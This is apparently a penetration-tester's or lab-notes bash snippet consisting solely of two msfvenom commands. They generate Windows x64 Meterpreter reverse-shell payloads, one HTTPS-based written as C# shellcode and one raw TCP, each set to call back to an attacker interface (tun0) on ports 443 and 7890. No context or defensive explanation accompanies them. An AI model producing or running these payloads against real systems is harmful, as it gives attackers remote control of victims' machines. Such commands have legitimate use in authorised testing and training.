```bash
msfvenom -p windows/x64/meterpreter/reverse_https LHOST=tun0 LPORT=443 -f csharp > cs.payload

msfvenom -p windows/x64/meterpreter_reverse_tcp LHOST=tun0 LPORT=7890 -f raw -o shell.txt
```